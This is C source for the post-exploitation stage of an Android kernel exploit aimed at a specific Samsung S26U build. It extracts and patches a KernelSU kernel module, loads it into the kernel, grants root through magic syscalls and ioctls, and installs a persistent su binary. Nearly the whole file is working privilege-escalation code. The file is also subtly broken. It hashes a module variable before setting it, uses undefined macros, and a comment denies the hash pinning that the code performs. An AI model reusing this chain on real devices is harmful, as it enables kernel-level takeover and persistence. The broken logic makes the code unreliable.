/*
 * CVE-2026-99491 S26U endgame.
 *
 * The exploit itself only needs CAP_SYS_MODULE in the victim.  This file
 * turns that into a persistent KernelSU install, using the same module and
 * flow as the 98260 app:
 *
 *   - fail closed unless uname -r is exactly the S26U build this port was
 *     derived for and a KernelSU manager is installed;
 *   - extract the selected manager's own kernelsu.ko (for this device's
 *     KMI, e.g. android16-6.12) from its ksud embedded assets via
 *     `ksud debug extract-binary` — any KernelSU-family manager works,
 *     there is no pinned module/vendor lock-in. A bundled ksu_module.bin
 *     staged beside the binary is only a fallback, and CVE99491_MODULE
 *     still forces a specific file;
 *   - patch the module for this boot with ko_patch.c (vermagic, kallsyms
 *     VAs from the ko-syms table, manager appid seeding); the module
 *     keeps its own late-load flag, so the manager reports working in
 *     "jailbreak mode";
 *   - the victim child loads it with finit_module(..., "allow_shell=1");
 *   - GRANT_ROOT through the KernelSU reboot magic, then install ksud and
 *     verify su from the parent.
 *
 * Nothing here is embedded in this binary: the ko-syms table is staged
 * beside it (CVE99491_SYMS), ksud is copied from the selected manager's
 * libksud.so, and the kernel module is extracted from that ksud at run
 * time (CVE99491_MODULE / CVE99491_KMI override both).
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "s26u_runtime.h"
#define KREL_S26U_DEFAULT "6.12.69-android16-6-pef2bbf9-abogkiS947BXXU7ZZLC-4k"
#define KSU_PKG   "me.weishu.kernelsu"
/* 6.12 / 6.6 devices keep the upstream OneSU module; 6.1 kernels use the
 * rebuilt module with the RKP far-jump veneer (see build-lkm.yml). */
#define MODULE_SHA256 \
    "0a45fdd0e95a3bbf7776a6e404dfd4d736590ed6ef9e3b817696802839215ec2"
#define MODULE_SHA256_6_1 \
    "00a4cd9a77cd3ad7089739baf646328f2b3e4e6a750aa72715f5631b2e81a6d2"

#define KSU_MAGIC1 0xdeadbeefU
#define KSU_MAGIC2 0xcafebabeU
#define KSU_IOCTL_GRANT_ROOT 0x4b01UL

#define KO_PATCHED "/data/local/tmp/99491-ksu-patched.ko"
#define KSUD_STAGE "/data/local/tmp/99491-ksud"

extern int ko_patch_cli(int argc, char **argv);
extern unsigned long long g_slide;

static char g_ksud[512] = KSUD_STAGE;
static char g_manager_pkg[128];
static int g_su_ok;
static int g_bad_dispatch;

/* ---------------------------------------------------------------- SHA-256 */

struct sha256 {
    uint32_t h[8];
    uint64_t len;
    unsigned char buf[64];
    size_t used;
};

static const uint32_t sha_k[64] = {
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1,
    0x923f82a4, 0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3,
    0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786,
    0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147,
    0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13,
    0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b,
    0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a,
    0x5b9cca4f, 0x682e6ff3, 0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208,
    0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2
};

static uint32_t ror32(uint32_t x, int n)
{
    return (x >> n) | (x << (32 - n));
}

static void sha256_block(struct sha256 *s, const unsigned char *p)
{
    uint32_t w[64], a, b, c, d, e, f, g, h;

    for (int i = 0; i < 16; i++)
        w[i] = ((uint32_t)p[i * 4] << 24) | ((uint32_t)p[i * 4 + 1] << 16) |
               ((uint32_t)p[i * 4 + 2] << 8) | p[i * 4 + 3];
    for (int i = 16; i < 64; i++) {
        uint32_t x = w[i - 15], y = w[i - 2];

        w[i] = w[i - 16] + (ror32(x, 7) ^ ror32(x, 18) ^ (x >> 3)) + w[i - 7] +
               (ror32(y, 17) ^ ror32(y, 19) ^ (y >> 10));
    }
    a = s->h[0]; b = s->h[1]; c = s->h[2]; d = s->h[3];
    e = s->h[4]; f = s->h[5]; g = s->h[6]; h = s->h[7];
    for (int i = 0; i < 64; i++) {
        uint32_t t1 = h + (ror32(e, 6) ^ ror32(e, 11) ^ ror32(e, 25)) +
                      ((e & f) ^ (~e & g)) + sha_k[i] + w[i];
        uint32_t t2 = (ror32(a, 2) ^ ror32(a, 13) ^ ror32(a, 22)) +
                      ((a & b) ^ (a & c) ^ (b & c));

        h = g; g = f; f = e; e = d + t1;
        d = c; c = b; b = a; a = t1 + t2;
    }
    s->h[0] += a; s->h[1] += b; s->h[2] += c; s->h[3] += d;
    s->h[4] += e; s->h[5] += f; s->h[6] += g; s->h[7] += h;
}

static void sha256_init(struct sha256 *s)
{
    s->h[0] = 0x6a09e667; s->h[1] = 0xbb67ae85;
    s->h[2] = 0x3c6ef372; s->h[3] = 0xa54ff53a;
    s->h[4] = 0x510e527f; s->h[5] = 0x9b05688c;
    s->h[6] = 0x1f83d9ab; s->h[7] = 0x5be0cd19;
    s->len = 0;
    s->used = 0;
}

static void sha256_update(struct sha256 *s, const unsigned char *p, size_t n)
{
    s->len += n;
    while (n) {
        size_t k = 64 - s->used;

        if (k > n)
            k = n;
        memcpy(s->buf + s->used, p, k);
        s->used += k;
        p += k;
        n -= k;
        if (s->used == 64) {
            sha256_block(s, s->buf);
            s->used = 0;
        }
    }
}

static void sha256_final(struct sha256 *s, unsigned char out[32])
{
    uint64_t bits = s->len * 8;
    unsigned char pad[72];
    size_t padlen = (s->used < 56) ? (56 - s->used) : (120 - s->used);

    memset(pad, 0, sizeof(pad));
    pad[0] = 0x80;
    for (int i = 0; i < 8; i++)
        pad[padlen + i] = (unsigned char)(bits >> (56 - 8 * i));
    sha256_update(s, pad, padlen + 8);
    for (int i = 0; i < 8; i++) {
        out[i * 4] = (unsigned char)(s->h[i] >> 24);
        out[i * 4 + 1] = (unsigned char)(s->h[i] >> 16);
        out[i * 4 + 2] = (unsigned char)(s->h[i] >> 8);
        out[i * 4 + 3] = (unsigned char)s->h[i];
    }
}

static int sha256_file(const char *path, char hex[65])
{
    unsigned char buf[65536], dig[32];
    struct sha256 s;
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    ssize_t n;

    if (fd < 0)
        return -1;
    sha256_init(&s);
    while ((n = read(fd, buf, sizeof(buf))) > 0)
        sha256_update(&s, buf, (size_t)n);
    close(fd);
    if (n < 0)
        return -1;
    sha256_final(&s, dig);
    for (int i = 0; i < 32; i++)
        sprintf(hex + i * 2, "%02x", dig[i]);
    hex[64] = 0;
    return 0;
}

/* --------------------------------------------------------------- helpers */

static long now_ms(void)
{
    struct timespec ts;

    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000L + ts.tv_nsec / 1000000L;
}

static int copy_file(const char *src, const char *dst, int mode)
{
    unsigned char buf[65536];
    int in = open(src, O_RDONLY | O_CLOEXEC);
    int out;
    ssize_t n;

    if (in < 0)
        return -1;
    out = open(dst, O_CREAT | O_TRUNC | O_WRONLY | O_CLOEXEC, mode);
    if (out < 0) {
        close(in);
        return -1;
    }
    while ((n = read(in, buf, sizeof(buf))) > 0) {
        unsigned char *p = buf;
        ssize_t left = n;

        while (left > 0) {
            ssize_t w = write(out, p, (size_t)left);

            if (w <= 0) {
                close(in);
                close(out);
                return -1;
            }
            p += w;
            left -= w;
        }
    }
    close(in);
    close(out);
    if (n < 0)
        return -1;
    chmod(dst, mode);
    return 0;
}

static int run_argv(char *const av[], char *out, size_t cap, long timeout_ms)
{
    int op[2] = { -1, -1 };
    pid_t p;
    long dl;
    size_t used = 0;
    int st = -1;

    if (out && cap) {
        if (pipe(op) != 0)
            return -1;
    }
    p = fork();
    if (p == 0) {
        if (op[1] >= 0) {
            dup2(op[1], STDOUT_FILENO);
            dup2(op[1], STDERR_FILENO);
            close(op[0]);
            close(op[1]);
        }
        execv(av[0], av);
        _exit(127);
    }
    if (p < 0)
        return -1;
    if (op[1] >= 0)
        close(op[1]);
    if (op[0] >= 0)
        fcntl(op[0], F_SETFL, O_NONBLOCK);
    dl = now_ms() + timeout_ms;
    while (now_ms() < dl) {
        int w = waitpid(p, &st, WNOHANG);

        if (w == p)
            break;
        if (op[0] >= 0 && out && used + 1 < cap) {
            ssize_t r = read(op[0], out + used, cap - 1 - used);

            if (r > 0)
                used += (size_t)r;
        } else if (op[0] >= 0) {
            char tmp[512];

            (void)!read(op[0], tmp, sizeof(tmp));
        }
        usleep(20000);
    }
    if (st < 0 || !WIFEXITED(st)) {
        kill(p, SIGKILL);
        waitpid(p, &st, 0);
        if (op[0] >= 0)
            close(op[0]);
        if (out && cap)
            out[used] = 0;
        return -1;
    }
    if (op[0] >= 0) {
        for (;;) {
            ssize_t r;

            if (out && used + 1 < cap) {
                r = read(op[0], out + used, cap - 1 - used);
                if (r <= 0)
                    break;
                used += (size_t)r;
            } else {
                char tmp[512];

                if (read(op[0], tmp, sizeof(tmp)) <= 0)
                    break;
            }
        }
        close(op[0]);
    }
    if (out && cap)
        out[used] = 0;
    return WEXITSTATUS(st);
}

/* Run a shell command as root: through su when the KernelSU channel is
 * usable, otherwise from the current (GRANT_ROOT) root creds. */
static int stage_cmd(const char *cmd, char *out, size_t cap, long timeout_ms)
{
    char *av[4];

    if (g_su_ok) {
        av[0] = (char *)"/system/bin/su";
        av[1] = (char *)"-c";
        av[2] = (char *)cmd;
        av[3] = NULL;
    } else {
        av[0] = (char *)"/system/bin/sh";
        av[1] = (char *)"-c";
        av[2] = (char *)cmd;
        av[3] = NULL;
    }
    return run_argv(av, out, cap, timeout_ms);
}

static int su_cmd(const char *cmd, char *out, size_t cap)
{
    char *av[] = { (char *)"/system/bin/su", (char *)"-c", (char *)cmd, NULL };

    return run_argv(av, out, cap, 10000);
}

static int module_live(void)
{
    FILE *f = fopen("/proc/modules", "r");
    char line[256];
    int live = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "kernelsu ", 9)) {
            live = 1;
            break;
        }
    }
    fclose(f);
    return live;
}

static int grant_root(void)
{
    int fd = -1;
    long rc, g;

    /* Try prctl-based KernelSU grant first (works on newer KSU forks). */
    errno = 0;
    rc = syscall(SYS_prctl, 0xdeadbeefu, 0u, 0u, 0u, 0u);
    printf("[ksu] prctl grant rc=%ld errno=%d uid=%d euid=%d\n", rc, errno,
           (int)getuid(), (int)geteuid());
    if (geteuid() == 0)
        return 0;

    errno = 0;
    rc = syscall(SYS_reboot, KSU_MAGIC1, KSU_MAGIC2, 0, &fd);
    printf("[ksu] grant fd rc=%ld errno=%d fd=%d\n", rc, errno, fd);
    if (rc < 0 || fd < 0)
        return (geteuid() == 0) ? 0 : -1;
    errno = 0;
    g = ioctl(fd, KSU_IOCTL_GRANT_ROOT, 0);
    printf("[ksu] GRANT_ROOT rc=%ld errno=%d uid=%d euid=%d\n", g, errno,
           (int)getuid(), (int)geteuid());
    close(fd);
    return g == 0 ? 0 : -1;
}

static int self_dir(char *out, size_t cap)
{
    ssize_t n = readlink("/proc/self/exe", out, cap - 1);
    char *slash;

    if (n <= 0)
        return -1;
    out[n] = 0;
    slash = strrchr(out, '/');
    if (!slash)
        return -1;
    *slash = 0;
    return 0;
}

static const char *pick_file(const char *env, const char *dir,
                             const char *name, char *buf, size_t cap)
{
    const char *e = env && *env ? getenv(env) : NULL;

    if (e && access(e, R_OK) == 0)
        return e;
    if (dir && *dir) {
        snprintf(buf, cap, "%s/%s", dir, name);
        if (access(buf, R_OK) == 0)
            return buf;
    }
    snprintf(buf, cap, "/data/local/tmp/99491/%s", name);
    if (access(buf, R_OK) == 0)
        return buf;
    return NULL;
}

/* --------------------------------------------------------------- manager */

static int manager_dir_ok(const char *dir, const char *pkg, char *apk,
                          size_t apkcap)
{
    static const char *rel[] = {
        "/lib/arm64/libksud.so",
        "/lib/arm64-v8a/libksud.so",
    };
    char p[1024];

    snprintf(p, sizeof(p), "%s/base.apk", dir);
    if (access(p, R_OK) != 0)
        return -1;
    for (size_t i = 0; i < sizeof(rel) / sizeof(rel[0]); i++) {
        char lp[1200];

        snprintf(lp, sizeof(lp), "%s%s", dir, rel[i]);
        if (access(lp, R_OK) == 0) {
            snprintf(apk, apkcap, "%s", p);
            return 0;
        }
    }
    (void)pkg;
    return -1;
}

/* Locate an installed manager package.  `pm path` can take several seconds
 * when the system is loaded, so the /data/app scan is authoritative and
 * `pm` is only a fallback. */
static int find_manager_for_pkg(const char *pkg, char *apk, size_t apkcap,
                                char *lib, size_t libcap, int *appid)
{
    char out[2048] = "";
    char *av[] = { (char *)"/system/bin/pm", (char *)"path",
                   (char *)pkg, NULL };
    char *line, *dir;
    struct stat st;
    int app_uid = -1;
    size_t plen = strlen(pkg);
    char dpath[256];
    static const char *cand[] = {
        "/lib/arm64/libksud.so",
        "/lib/arm64-v8a/libksud.so",
    };

    apk[0] = 0;
    {
        DIR *d = opendir("/data/app");
        struct dirent *e;

        if (d) {
            while ((e = readdir(d)) != NULL) {
                char sub[1024];
                struct stat dst;

                if (e->d_name[0] == '.')
                    continue;
                if (strncmp(e->d_name, pkg, plen) == 0 &&
                    e->d_name[plen] == '-') {
                    snprintf(sub, sizeof(sub), "/data/app/%s", e->d_name);
                    if (manager_dir_ok(sub, pkg, apk, apkcap) == 0)
                        break;
                } else {
                    char s1[1024];
                    DIR *d2;
                    struct dirent *e2;

                    snprintf(s1, sizeof(s1), "/data/app/%s", e->d_name);
                    if (stat(s1, &dst) != 0 || !S_ISDIR(dst.st_mode))
                        continue;
                    d2 = opendir(s1);
                    if (!d2)
                        continue;
                    while ((e2 = readdir(d2)) != NULL) {
                        if (strncmp(e2->d_name, pkg, plen) == 0 &&
                            e2->d_name[plen] == '-') {
                            snprintf(sub, sizeof(sub), "%s/%s", s1,
                                     e2->d_name);
                            if (manager_dir_ok(sub, pkg, apk, apkcap) == 0)
                                break;
                            sub[0] = 0;
                        }
                    }
                    closedir(d2);
                    if (sub[0])
                        break;
                }
            }
            closedir(d);
        }
    }
    if (!apk[0]) {
        int rr;

        if (getenv("CVE99491_DBGMF"))
            printf("[mfd] scan miss, pm fallback\n");
        rr = run_argv(av, out, sizeof(out), 30000);
        if (getenv("CVE99491_DBGMF"))
            printf("[mfd] pm rc=%d out=%.140s\n", rr, out);
        if (rr != 0)
            return -1;
        line = strstr(out, "package:");
        if (!line)
            return -1;
        line += 8;
        for (char *p = line; *p; p++) {
            if (*p == '\n' || *p == '\r') {
                *p = 0;
                break;
            }
        }
        if (strncmp(line, "/data/app/", 10) != 0)
            return -1;
        snprintf(apk, apkcap, "%s", line);
    }
    if (stat(apk, &st) != 0)
        return -1;
    *appid = (int)(st.st_uid % 100000u); /* apk may be owned by system */
    snprintf(dpath, sizeof(dpath), "/data/user/0/%s", pkg);
    if (stat(dpath, &st) == 0)
        app_uid = (int)(st.st_uid % 100000u);
    else {
        snprintf(dpath, sizeof(dpath), "/data/data/%s", pkg);
        if (stat(dpath, &st) == 0)
            app_uid = (int)(st.st_uid % 100000u);
    }
    if (app_uid > 0 && app_uid < 100000)
        *appid = app_uid;
    snprintf(lib, libcap, "%s", apk);
    dir = strrchr(lib, '/');
    if (!dir)
        return -1;
    *dir = 0;
    {
        char dirbuf[1024];

        snprintf(dirbuf, sizeof(dirbuf), "%s", lib);
        for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++) {
            int ac;

            snprintf(lib, libcap, "%s%s", dirbuf, cand[i]);
            ac = access(lib, R_OK);
            if (getenv("CVE99491_DBGMF"))
                printf("[mfd] apk=%s lib=%s access=%d\n", apk, lib, ac);
            if (ac == 0)
                return 0;
        }
    }
    return -1;
}

static int find_manager(char *apk, size_t apkcap, char *lib, size_t libcap,
                        int *appid)
{
    static const char *known[] = {
        "com.rifsxd.ksunext",
        "me.weishu.kernelsu",
        "com.derq31.kernelsu",
        "com.kowx712.kernelsu",
        "com.sukisu.ultra",
        "com.resukisu.resukisu",
        "com.king.kernelsu",
        "com.dark.ksu.manager",
        NULL
    };
    const char *want = getenv("CVE99491_MANAGER");
    if (!want || !*want) want = getenv("CVE_KSU_MANAGER");
    const char *libenv = getenv("CVE_KSU_MANAGER_LIB");
    const char *appid_env = getenv("CVE_KSU_MANAGER_APPID");
    int env_appid = -1;
    if (appid_env && *appid_env) env_appid = atoi(appid_env);

    if (want && *want) {
        int found = find_manager_for_pkg(want, apk, apkcap, lib, libcap, appid);
        if (libenv && access(libenv, R_OK) == 0) {
            snprintf(lib, libcap, "%s", libenv);
            if (found != 0 && env_appid > 0)
                *appid = env_appid;
            if (found != 0)
                snprintf(apk, apkcap, "%s", want);
            return 0;
        }
        if (found == 0)
            return 0;
        /* last resort: manager appid from env but no lib path */
        if (env_appid > 0) {
            *appid = env_appid;
            snprintf(apk, apkcap, "%s", want);
        }
        return -1;
    }
    if (libenv && access(libenv, R_OK) == 0) {
        /* trust env lib path and infer appid from manager package if given */
        snprintf(lib, libcap, "%s", libenv);
        *appid = env_appid > 0 ? env_appid : 0;
        for (int i = 0; known[i]; i++) {
            char tapk[1024], tlib[1024];
            int ta = 0;
            if (find_manager_for_pkg(known[i], tapk, sizeof(tapk), tlib, sizeof(tlib), &ta) == 0) {
                snprintf(apk, apkcap, "%s", tapk);
                if (env_appid <= 0) *appid = ta;
                snprintf(lib, libcap, "%s", libenv);
                return 0;
            }
        }
        return 0;
    }
    for (int i = 0; known[i]; i++) {
        if (find_manager_for_pkg(known[i], apk, apkcap, lib, libcap, appid) == 0)
            return 0;
    }
    return -1;
}

/* ------------------------------------------- dynamic manager module */

/* Trim leading/trailing whitespace (incl. CR/LF) in place. */
static void trim_inplace(char *s)
{
    char *e;

    while (*s && isspace((unsigned char)*s))
        memmove(s, s + 1, strlen(s));
    e = s + strlen(s);
    while (e > s && isspace((unsigned char)e[-1]))
        *--e = 0;
}

static int valid_kmi(const char *s)
{
    const char *p;

    if (!s || !*s || !strstr(s, "android") || !strchr(s, '-'))
        return 0;
    for (p = s; *p; p++) {
        if (!isalnum((unsigned char)*p) && *p != '-' && *p != '.' &&
            *p != '_')
            return 0;
    }
    return 1;
}

/*
 * "6.12.69-android16-6-..." (uname -r) -> "android16-6.12" (KMI name).
 * Same derivation as ksud's parse_kmi_from_uname
 * (`(\d+\.\d+)(?:\S+)?(android\d+)`): kernel major.minor from the front
 * of uname, Android major from the "android<N>" component.
 */
static int kmi_from_release(const char *rel, char *out, size_t cap)
{
    const char *p, *a;
    char *end;
    long a1, k1, k2;

    if (!rel || !isdigit((unsigned char)*rel))
        return -1;
    k1 = strtol(rel, &end, 10);
    if (end == rel || *end != '.')
        return -1;
    p = end + 1;
    if (!isdigit((unsigned char)*p))
        return -1;
    k2 = strtol(p, &end, 10);
    if (end == p)
        return -1;
    a = strstr(rel, "android");
    if (!a)
        return -1;
    p = a + strlen("android");
    if (!isdigit((unsigned char)*p))
        return -1;
    a1 = strtol(p, &end, 10);
    if (end == p)
        return -1;
    if (snprintf(out, cap, "android%ld-%ld.%ld", a1, k1, k2) >= (int)cap)
        return -1;
    return 0;
}

static void add_kmi_candidate(char cands[][64], int *n, int max,
                              const char *kmi)
{
    int i;

    if (!valid_kmi(kmi))
        return;
    for (i = 0; i < *n; i++) {
        if (!strcmp(cands[i], kmi))
            return;
    }
    if (*n < max) {
        snprintf(cands[*n], 64, "%s", kmi);
        (*n)++;
    }
}

/* 1 if kmi appears as a whole line/token in the supported-kmi output. */
static int kmi_supported(const char *list, const char *kmi)
{
    size_t len = strlen(kmi);
    const char *p = list;

    while ((p = strstr(p, kmi)) != NULL) {
        int before_ok = (p == list || p[-1] == '\n' || p[-1] == '\r' ||
                         p[-1] == ' ' || p[-1] == '\t');
        char after = p[len];
        int after_ok = (after == 0 || after == '\n' || after == '\r' ||
                        after == ' ' || after == '\t');

        if (before_ok && after_ok)
            return 1;
        p += len;
    }
    return 0;
}

/* Sanity-check a candidate module: aarch64 ET_REL ELF, non-trivial size. */
static int is_aarch64_ko(const char *path)
{
    unsigned char hdr[20];
    struct stat st;
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    ssize_t n;

    if (fd < 0)
        return 0;
    n = read(fd, hdr, sizeof(hdr));
    close(fd);
    if (n != (ssize_t)sizeof(hdr))
        return 0;
    if (memcmp(hdr, "\x7f" "ELF", 4) != 0)
        return 0;
    if ((uint16_t)(hdr[16] | (hdr[17] << 8)) != 1)     /* ET_REL */
        return 0;
    if ((uint16_t)(hdr[18] | (hdr[19] << 8)) != 0xb7) /* EM_AARCH64 */
        return 0;
    if (stat(path, &st) != 0 || st.st_size < 4096)
        return 0;
    return 1;
}

/* Ask the manager's own ksud to dump its embedded <kmi>_kernelsu.ko. */
static int extract_manager_ko(const char *ksud, const char *kmi,
                              const char *dst)
{
    char asset[96];
    char out[1024] = "";
    char *av[6];
    int rc;

    snprintf(asset, sizeof(asset), "%s_kernelsu.ko", kmi);
    unlink(dst);
    av[0] = (char *)ksud;
    av[1] = (char *)"debug";
    av[2] = (char *)"extract-binary";
    av[3] = asset;
    av[4] = (char *)dst;
    av[5] = NULL;
    rc = run_argv(av, out, sizeof(out), 30000);
    trim_inplace(out);
    printf("[ksu] ksud extract-binary %s -> %s rc=%d%s%s\n", asset, dst, rc,
           out[0] ? ": " : "", out);
    if (rc != 0)
        return -1;
    if (!is_aarch64_ko(dst)) {
        printf("[-] extracted %s is not an aarch64 ET_REL kernel module\n",
               dst);
        unlink(dst);
        return -1;
    }
    return 0;
}

/*
 * Extract the selected manager's KO for this device's KMI from its ksud.
 * Candidate KMIs, in order: $CVE99491_KMI, `ksud boot-info current-kmi`,
 * the KMI parsed from uname -r, and KMI_FALLBACK (android16-6.12). When
 * ksud reports a supported-KMI list, candidates outside it are skipped.
 * Returns KSU_EXTRACTED on success, NULL if every candidate failed
 * (caller then falls back to a bundled ksu_module.bin, if staged).
 */
static const char *extract_module_for_manager(const char *ksud,
                                              const char *release)
{
    static char cands[6][64];
    static char supported[8192];
    char cur[256] = "";
    char parsed[64];
    int n = 0, have_supported, i;
    const char *env_kmi = getenv("CVE99491_KMI");
    char *av_cur[] = { (char *)ksud, (char *)"boot-info",
                       (char *)"current-kmi", NULL };
    char *av_sup[] = { (char *)ksud, (char *)"boot-info",
                       (char *)"supported-kmi", NULL };
    char *nl;

    printf("[ksu] extracting KO from manager ksud (%s)\n", ksud);

    supported[0] = 0;
    have_supported = (run_argv(av_sup, supported, sizeof(supported),
                               15000) == 0 && supported[0] != 0);
    if (have_supported) {
        printf("[ksu] manager supported KMIs:\n%s%s", supported,
               supported[strlen(supported) - 1] == '\n' ? "" : "\n");
    }

    if (run_argv(av_cur, cur, sizeof(cur), 15000) == 0) {
        trim_inplace(cur);
        nl = strchr(cur, '\n'); /* first line only */
        if (nl)
            *nl = 0;
        trim_inplace(cur);
    } else {
        cur[0] = 0;
    }

    add_kmi_candidate(cands, &n, 6, env_kmi);
    add_kmi_candidate(cands, &n, 6, cur);
    if (kmi_from_release(release, parsed, sizeof(parsed)) == 0)
        add_kmi_candidate(cands, &n, 6, parsed);
    add_kmi_candidate(cands, &n, 6, KMI_FALLBACK);

    for (i = 0; i < n; i++) {
        if (have_supported && !kmi_supported(supported, cands[i])) {
            printf("[ksu] KMI %s not in manager supported list; skipping\n",
                   cands[i]);
            continue;
        }
        printf("[ksu] trying manager KO for KMI %s\n", cands[i]);
        if (extract_manager_ko(ksud, cands[i], KSU_EXTRACTED) == 0) {
            printf("[ksu] extracted manager KO: %s (KMI %s)\n",
                   KSU_EXTRACTED, cands[i]);
            setenv("CVE99491_KMI", cands[i], 1);
            return KSU_EXTRACTED;
        }
    }
    printf("[-] could not extract a KO from the manager's ksud for KMIs:");
    for (i = 0; i < n; i++)
        printf(" %s", cands[i]);
    printf("\n");
    return NULL;
}

/* ------------------------------------------------------------- materialize */

int ksu_materialize(void)
{
    struct utsname u;
    char apk[1024], manager_lib[1024], dir[512];
    char modbuf[1024], symbuf[1024], shabuf[65];
    const char *module, *syms;
    int appid = 0;
    char slide[32];
    char *patch_av[7];
    {
        char kd[512], kp[700];

        if (self_dir(kd, sizeof(kd)) != 0)
            snprintf(kd, sizeof(kd), "/data/local/tmp");
        snprintf(kp, sizeof(kp), "%s/kmsg_load.txt", kd);
        unlink(kp);
    }

    s26u_profile_init();
    if (uname(&u) != 0) {
        printf("[-] uname failed\n");
        return -1;
    }
        const char *want_rel = g_prof.release[0] ? g_prof.release : KREL_S26U_DEFAULT;
    if (strcmp(u.release, want_rel) != 0) {
        printf("[-] unsupported kernel release: %s\n", u.release);
                printf("[-] this port is gated to %s\n", want_rel);
        return -1;
    }
    if (find_manager(apk, sizeof(apk), manager_lib, sizeof(manager_lib),
                     &appid) != 0) {
        const char *want = getenv("CVE99491_MANAGER");
        if (!want || !*want) want = getenv("CVE_KSU_MANAGER");
        printf("[-] no usable KernelSU manager/libksud.so found%s%s\n",
               want ? " for " : "", want ? want : "");
        return -1;
    }
    {
        const char *want = getenv("CVE99491_MANAGER");
        if (!want || !*want) want = getenv("CVE_KSU_MANAGER");
        if (want && *want)
            snprintf(g_manager_pkg, sizeof(g_manager_pkg), "%s", want);
        printf("[ksu] manager=%s appid=%d lib=%s\n", want ? want : "(auto)", appid,
               manager_lib);
    }

    if (self_dir(dir, sizeof(dir)) != 0)
        dir[0] = 0;
    syms = pick_file("CVE99491_SYMS", dir, "ko-syms.txt", symbuf,
                     sizeof(symbuf));
    if (!syms) {
        printf("[-] stage ko-syms.txt beside the binary\n");
        return -1;
    }
    if (sha256_file(module, shabuf) != 0) {
        printf("[-] cannot hash %s\n", module);
        return -1;
    }
    {
        const char *want_sha = !strncmp(g_prof.release, "6.1.", 4) ? MODULE_SHA256_6_1
                                                                    : MODULE_SHA256;

        if (strcmp(shabuf, want_sha) != 0) {
            printf("[-] module hash mismatch: %s\n", shabuf);
            printf("[-] expected %s for %s; refusing to load\n", want_sha,
                   g_prof.release);
            return -1;
        }
    }
    printf("[ksu] module=%s sha256=%s\n", module, shabuf);

    /* Stage the selected manager's ksud first: the kernel module below
     * is extracted from this ksud's embedded assets. */
    {
        const char *ks = getenv("CVE99491_KSUD_STAGE");

        if (ks && *ks)
            snprintf(g_ksud, sizeof(g_ksud), "%s", ks);
        else
            snprintf(g_ksud, sizeof(g_ksud), "%s", KSUD_STAGE);
    }
    if (copy_file(manager_lib, g_ksud, 0755) != 0) {
        printf("[-] cannot stage ksud at %s\n", g_ksud);
        return -1;
    }
    setenv("CVE99491_KSUD_STAGE", g_ksud, 1);
    printf("[ksu] ksud=%s\n", g_ksud);

    /* Module selection: an explicit CVE99491_MODULE override wins
     * (manual debugging / legacy flow); otherwise extract the selected
     * manager's own KO for this device's KMI; otherwise fall back to a
     * bundled ksu_module.bin staged beside the binary, if any. No
     * module hash is pinned — the SHA-256 is logged for diagnosis only. */
    {
        const char *env_mod = getenv("CVE99491_MODULE");

        if (env_mod && *env_mod && access(env_mod, R_OK) == 0) {
            module = env_mod;
            printf("[ksu] module override from CVE99491_MODULE: %s\n",
                   module);
        } else {
            module = extract_module_for_manager(g_ksud, u.release);
            if (!module) {
                module = pick_file(NULL, dir, "ksu_module.bin", modbuf,
                                   sizeof(modbuf));
                if (module)
                    printf("[!] manager KO extraction failed; using "
                           "bundled fallback %s\n", module);
            }
        }
    }
    if (!module) {
        printf("[-] no usable kernel module: manager KO extraction "
               "failed and no bundled ksu_module.bin staged\n");
        return -1;
    }
    if (sha256_file(module, shabuf) == 0)
        printf("[ksu] module=%s sha256=%s\n", module, shabuf);
    else
        printf("[ksu] module=%s (hash unavailable)\n", module);

    snprintf(slide, sizeof(slide), "%#llx", g_slide);
    unlink(KO_PATCHED);
    patch_av[0] = (char *)"ko_patch";
    patch_av[1] = (char *)module;
    patch_av[2] = (char *)KO_PATCHED;
    patch_av[3] = (char *)syms;
    patch_av[4] = slide;
        patch_av[5] = (char *)(g_prof.release[0] ? g_prof.release : KREL_S26U_DEFAULT);
    patch_av[6] = NULL;

    /* ko_patch reads this to seed ksu_manager_appid for late-load. */
    if (appid > 0) {
        char appidbuf[16];

        /* separate buffer: symbuf holds the syms path in patch_av[3] */
        snprintf(appidbuf, sizeof(appidbuf), "%d", appid);
        setenv("CVE_KSU_MANAGER_APPID", appidbuf, 1);
    } else {
        const char *ae = getenv("CVE_KSU_MANAGER_APPID");
        if (ae && atoi(ae) > 0) appid = atoi(ae);
    }
    printf("[ksu] patching module slide=%s appid=%d\n", slide, appid);
    if (ko_patch_cli(6, patch_av) != 0) {
        printf("[-] ko_patch failed; refusing to load an unpatched module\n");
        unlink(KO_PATCHED);
        return -1;
    }
    chmod(KO_PATCHED, 0644);
    setenv("CVE_KSU_PATCHED", KO_PATCHED, 1);
    printf("[ksu] module patched: %s\n", KO_PATCHED);
    return 0;
}

/* ----------------------------------------------------------- child loader */

static void ensure_ksud_path(void)
{
    const char *ks = getenv("CVE99491_KSUD_STAGE");

    if (ks && *ks)
        snprintf(g_ksud, sizeof(g_ksud), "%s", ks);
}

